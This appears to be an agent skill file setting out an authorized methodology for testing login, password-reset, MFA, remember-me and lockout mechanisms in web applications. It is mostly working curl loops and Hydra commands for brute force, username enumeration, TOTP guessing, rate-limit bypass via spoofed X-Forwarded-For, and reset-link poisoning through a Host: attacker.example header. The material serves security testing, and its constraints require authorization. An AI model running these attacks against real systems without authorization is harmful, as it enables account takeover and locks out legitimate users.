---
name: authentication-testing-methodology
description: >
  Structured auth testing: login brute-force, credential stuffing, password
  policy validation, password reset flow, MFA bypass, remember-me testing,
  account lockout behavior. Use when performing systematic authentication
  security testing on web applications.
---

# Authentication Testing Methodology

## Purpose

Provide a structured methodology for testing authentication mechanisms in
web applications. This skill covers credential validation, password policies,
account recovery flows, multi-factor authentication, session token generation,
and account lockout behaviors with practical commands and tool references.

## Prerequisites

- Burp Suite or Caido configured as web proxy
- cURL and httpie installed
- Hydra, Medusa, or similar credential testing tools
- SecLists credential wordlists
- At least two test accounts with known credentials
- Access to email for password reset testing (test mailbox)
- Written authorization explicitly covering authentication testing
- Understanding of the application's authentication flow

## Core Workflow

### Phase 1 — Authentication Flow Mapping

Map all authentication-related endpoints and mechanisms.

```bash
# Identify login endpoints
for path in /login /signin /auth /api/auth/login /api/login /oauth/token \
  /api/v1/auth /sso/login /cas/login /saml/login; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" https://target.example$path)
  [ "$CODE" != "404" ] && echo "$CODE $path"
done

# Identify registration endpoints
for path in /register /signup /api/register /api/v1/register /create-account; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" https://target.example$path)
  [ "$CODE" != "404" ] && echo "$CODE $path"
done

# Identify password reset endpoints
for path in /forgot-password /reset-password /api/forgot-password \
  /api/reset-password /password/reset /account/recover; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" https://target.example$path)
  [ "$CODE" != "404" ] && echo "$CODE $path"
done

# Capture the full login flow through proxy
# 1. Open browser with proxy
# 2. Navigate to login page
# 3. Attempt login with valid and invalid credentials
# 4. Document: HTTP method, parameters, response codes, headers, tokens

# Check authentication method
curl -sI https://target.example/protected-page
# Look for: WWW-Authenticate header (Basic, Bearer, Digest, Negotiate)

# Check for multiple authentication endpoints (API vs web)
curl -s -X POST https://target.example/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"test","password":"test"}' -o /dev/null -w "%{http_code}"

curl -s -X POST https://target.example/login \
  -d "username=test&password=test" -o /dev/null -w "%{http_code}"
```

### Phase 2 — Password Policy Validation

Test password requirements for weaknesses.

```bash
# Test minimum password length
for len in 1 2 3 4 5 6 7 8 10 12; do
  PASS=$(python3 -c "print('A' * $len)")
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/register \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"testlen${len}\",\"password\":\"${PASS}\",\"email\":\"testlen${len}@test.example\"}")
  echo "Length $len: HTTP $CODE"
done

# Test maximum password length
for len in 64 100 128 256 500 1000 10000; do
  PASS=$(python3 -c "print('Aa1!' + 'x' * ($len - 4))")
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/register \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"testmax${len}\",\"password\":\"${PASS}\",\"email\":\"testmax${len}@test.example\"}")
  echo "Length $len: HTTP $CODE"
done

# Test password complexity requirements
declare -A PASSWORDS=(
  ["lowercase_only"]="abcdefghijkl"
  ["uppercase_only"]="ABCDEFGHIJKL"
  ["numbers_only"]="123456789012"
  ["no_special"]="Abcdefgh1234"
  ["no_uppercase"]="abcdefgh123!"
  ["no_number"]="Abcdefghijkl!"
  ["common_password"]="Password123!"
  ["dictionary_word"]="Sunshine12345!"
  ["sequential"]="Abcdef123456!"
  ["repeated"]="AAAAaaaa1111!"
)

for desc in "${!PASSWORDS[@]}"; do
  PASS="${PASSWORDS[$desc]}"
  RESP=$(curl -s -X POST https://target.example/api/register \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"test_${desc}\",\"password\":\"${PASS}\",\"email\":\"test_${desc}@test.example\"}")
  echo "$desc ($PASS): $(echo $RESP | jq -r '.message // .error // .status' 2>/dev/null)"
done

# Test password truncation (is password silently truncated?)
# Register with long password, login with truncated version
curl -s -X POST https://target.example/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"trunctest","password":"VeryLongPassword123!ExtraChars","email":"trunc@test.example"}'

curl -s -X POST https://target.example/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"trunctest","password":"VeryLongPassword"}'
```

### Phase 3 — Credential Brute-Force and Stuffing

Test resistance to automated credential attacks.

```bash
# Username enumeration via login response differences
for user in admin root administrator test user1 guest operator; do
  RESP=$(curl -s -X POST https://target.example/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$user\",\"password\":\"wrongpassword\"}")
  SIZE=$(echo "$RESP" | wc -c)
  MSG=$(echo "$RESP" | jq -r '.message // .error' 2>/dev/null)
  echo "$user: size=$SIZE msg=$MSG"
done

# Username enumeration via timing difference
for user in admin nonexistentuser12345 root test; do
  TIME=$(curl -s -o /dev/null -w "%{time_total}" -X POST \
    https://target.example/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$user\",\"password\":\"wrongpassword\"}")
  echo "$user: ${TIME}s"
done

# Username enumeration via registration
for user in admin root test operator; do
  RESP=$(curl -s -X POST https://target.example/api/register \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$user\",\"password\":\"TestPass123!\",\"email\":\"$user@test.example\"}")
  echo "$user: $(echo $RESP | jq -r '.message // .error' 2>/dev/null)"
done

# Controlled brute-force with Hydra (with authorization)
hydra -l admin -P /SecLists/Passwords/Common-Credentials/top-100.txt \
  target.example https-post-form \
  "/api/login:username=^USER^&password=^PASS^:Invalid credentials" \
  -t 4 -w 5

# Rate limiting detection
for i in $(seq 1 30); do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"admin\",\"password\":\"wrong$i\"}")
  echo "Attempt $i: HTTP $CODE"
  [ "$CODE" = "429" ] && echo "Rate limited at attempt $i" && break
done

# Test rate limiting bypass techniques
curl -s -o /dev/null -w "%{http_code}" \
  -H "X-Forwarded-For: 10.0.0.$((RANDOM%255))" \
  -X POST https://target.example/api/login \
  -d '{"username":"admin","password":"wrong"}'
```

### Phase 4 — Password Reset Flow Testing

Test the password reset mechanism for vulnerabilities.

```bash
# Test password reset initiation
curl -s -X POST https://target.example/api/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email":"test@test.example"}' | jq .

# Test for user enumeration via password reset
for email in admin@target.example nobody@target.example root@target.example; do
  RESP=$(curl -s -X POST https://target.example/api/forgot-password \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"$email\"}")
  SIZE=$(echo "$RESP" | wc -c)
  echo "$email: size=$SIZE $(echo $RESP | jq -r '.message' 2>/dev/null)"
done

# Test reset token predictability
# Request multiple tokens and compare patterns
for i in $(seq 1 5); do
  curl -s -X POST https://target.example/api/forgot-password \
    -d '{"email":"test@test.example"}' > /dev/null
done
# Check email for tokens — look for patterns, sequential values, timestamps

# Test reset token expiration
# 1. Request a reset token
# 2. Wait for the documented expiration period
# 3. Attempt to use the expired token
RESET_TOKEN="captured_token"
curl -s -X POST https://target.example/api/reset-password \
  -H "Content-Type: application/json" \
  -d "{\"token\":\"$RESET_TOKEN\",\"password\":\"NewPass123!\"}" | jq .

# Test reset token reuse (should be single-use)
# Use the same token twice
curl -s -X POST https://target.example/api/reset-password \
  -d "{\"token\":\"$RESET_TOKEN\",\"password\":\"NewPass123!\"}" | jq .
curl -s -X POST https://target.example/api/reset-password \
  -d "{\"token\":\"$RESET_TOKEN\",\"password\":\"AnotherPass456!\"}" | jq .

# Host header injection in password reset
curl -s -X POST https://target.example/api/forgot-password \
  -H "Host: attacker.example" \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@test.example"}' | jq .

# Test for token in URL (insecure transmission)
# Check if reset link appears in Referer header when clicking external links
```

### Phase 5 — Multi-Factor Authentication Bypass

Test MFA implementations for weaknesses.

```bash
# Test MFA enforcement — can you skip the MFA step?
# After primary authentication, try accessing protected resources directly
curl -s -H "Authorization: Bearer $PRE_MFA_TOKEN" \
  https://target.example/api/dashboard | jq .

# Brute-force TOTP codes (6-digit)
# Only if explicitly authorized and rate limiting is being tested
for code in $(seq -w 000000 000100); do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/mfa/verify \
    -H "Authorization: Bearer $PRE_MFA_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"code\":\"$code\"}")
  echo "$code: HTTP $CODE"
  [ "$CODE" = "200" ] && echo "VALID CODE: $code" && break
  [ "$CODE" = "429" ] && echo "Rate limited at $code" && break
done

# Test MFA code reuse (should be single-use for TOTP)
VALID_CODE="123456"
curl -s -X POST https://target.example/api/mfa/verify \
  -H "Authorization: Bearer $PRE_MFA_TOKEN" \
  -d "{\"code\":\"$VALID_CODE\"}" | jq .
# Try same code again
curl -s -X POST https://target.example/api/mfa/verify \
  -H "Authorization: Bearer $PRE_MFA_TOKEN" \
  -d "{\"code\":\"$VALID_CODE\"}" | jq .

# Test backup codes
curl -s -X POST https://target.example/api/mfa/verify \
  -H "Authorization: Bearer $PRE_MFA_TOKEN" \
  -d '{"code":"backup-code-here","type":"backup"}' | jq .

# Test MFA disable without re-authentication
curl -s -X DELETE https://target.example/api/mfa \
  -H "Authorization: Bearer $AUTHENTICATED_TOKEN" | jq .

# Test response manipulation (change MFA response from 401 to 200)
# Use proxy to modify response — if the client accepts the modified response,
# the MFA check is client-side only
```

### Phase 6 — Remember-Me and Persistent Login

Test persistent authentication mechanisms.

```bash
# Test remember-me cookie generation
curl -s -c - -X POST https://target.example/login \
  -d "username=test&password=test&remember=true" | grep -i remember

# Analyze remember-me token
# Check for: predictability, user data, base64-encoded credentials
REMEMBER_TOKEN="captured_remember_token"
echo "$REMEMBER_TOKEN" | base64 -d 2>/dev/null

# Test remember-me cookie after password change
# 1. Login with remember-me
# 2. Change password
# 3. Test if old remember-me cookie still works
curl -s -b "remember_me=$REMEMBER_TOKEN" \
  https://target.example/dashboard | head -20

# Test remember-me cookie after logout
curl -s -X POST https://target.example/logout \
  -H "Cookie: session=xxx; remember_me=$REMEMBER_TOKEN"
# Attempt to use remember-me cookie after logout
curl -s -b "remember_me=$REMEMBER_TOKEN" \
  https://target.example/dashboard -o /dev/null -w "%{http_code}"

# Check remember-me cookie attributes
curl -sI -X POST https://target.example/login \
  -d "username=test&password=test&remember=true" | grep -i set-cookie
# Verify: Secure, HttpOnly, SameSite, reasonable expiration
```

### Phase 7 — Account Lockout and Rate Limiting

Test account protection mechanisms.

```bash
# Determine lockout threshold
for i in $(seq 1 25); do
  RESP=$(curl -s -X POST https://target.example/api/login \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"testuser\",\"password\":\"wrong$i\"}")
  STATUS=$(echo $RESP | jq -r '.message // .error' 2>/dev/null)
  HTTP=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/login \
    -d "{\"username\":\"testuser\",\"password\":\"wrong$i\"}")
  echo "Attempt $i: HTTP $HTTP - $STATUS"
done

# Test lockout duration
# After triggering lockout, wait and retry at intervals
for wait in 60 300 600 900 1800; do
  echo "Waiting ${wait}s..."
  sleep $wait
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/api/login \
    -d '{"username":"testuser","password":"CorrectPass123!"}')
  echo "After ${wait}s: HTTP $CODE"
  [ "$CODE" = "200" ] && echo "Lockout duration: ~${wait}s" && break
done

# Test if lockout applies to valid credentials too
# After locking out, try with correct password
curl -s -X POST https://target.example/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"CorrectPass123!"}' | jq .

# Test CAPTCHA enforcement
# Check if CAPTCHA appears after N failed attempts
# Verify CAPTCHA cannot be bypassed by:
# - Removing CAPTCHA parameter
# - Sending empty CAPTCHA value
# - Reusing a CAPTCHA token
curl -s -X POST https://target.example/api/login \
  -d '{"username":"test","password":"test","captcha":""}' | jq .

# Document findings
echo "Lockout threshold: X attempts"
echo "Lockout duration: Y seconds"
echo "Rate limiting: Z requests per minute"
echo "CAPTCHA: appears after N failures"
echo "Username enumeration: possible via [method]"
```

## Quick Reference

| Test Area           | Tools                       | Key Technique                  |
|---------------------|-----------------------------|--------------------------------|
| Flow Mapping        | Burp Suite, curl            | Endpoint discovery             |
| Password Policy     | curl, Python scripts        | Boundary value testing         |
| Brute-Force         | Hydra, Burp Intruder        | Wordlist-based credential test |
| Username Enum       | curl, ffuf                  | Response differential analysis |
| Password Reset      | curl, Burp                  | Token analysis, Host injection |
| MFA Bypass          | Burp, curl                  | Skip, brute-force, replay      |
| Remember-Me         | curl, Burp                  | Token analysis, persistence    |
| Account Lockout     | curl, scripts               | Threshold and bypass testing   |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **hydra** | Network login brute-forcer | `apt install hydra` |
| **patator** | Multi-purpose modular brute-forcer | `apt install patator` |
| **jwt_tool** | JWT manipulation, cracking, exploitation | `git clone https://github.com/ticarpi/jwt_tool` |
| **hashcat** | Password/JWT secret cracking | `apt install hashcat` |
| **Burp Suite** | Intercepting proxy, Intruder, Repeater | `apt install burpsuite` |
| **ffuf** | Credential stuffing and auth fuzzing | `apt install ffuf` |
| **Turbo Intruder** | High-speed auth testing | Burp BApp Store |
| **Autorize** | Authorization enforcement detection | Burp BApp Store |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- Brute-force testing can lock out real accounts — always use dedicated test accounts
- Rate limiting tests must stay within engagement rules of engagement
- Password reset testing requires access to test email accounts
- MFA brute-force is only appropriate against test accounts with explicit authorization
- Username enumeration may be considered low severity but should still be reported
- Account lockout testing is destructive — coordinate timing with the client
- Do not test credential stuffing with real leaked credential databases
- Remember-me token analysis should not involve decrypting production user tokens
- Always verify findings manually; automated tools produce false positives
- Document the exact lockout threshold and recovery procedure for the report
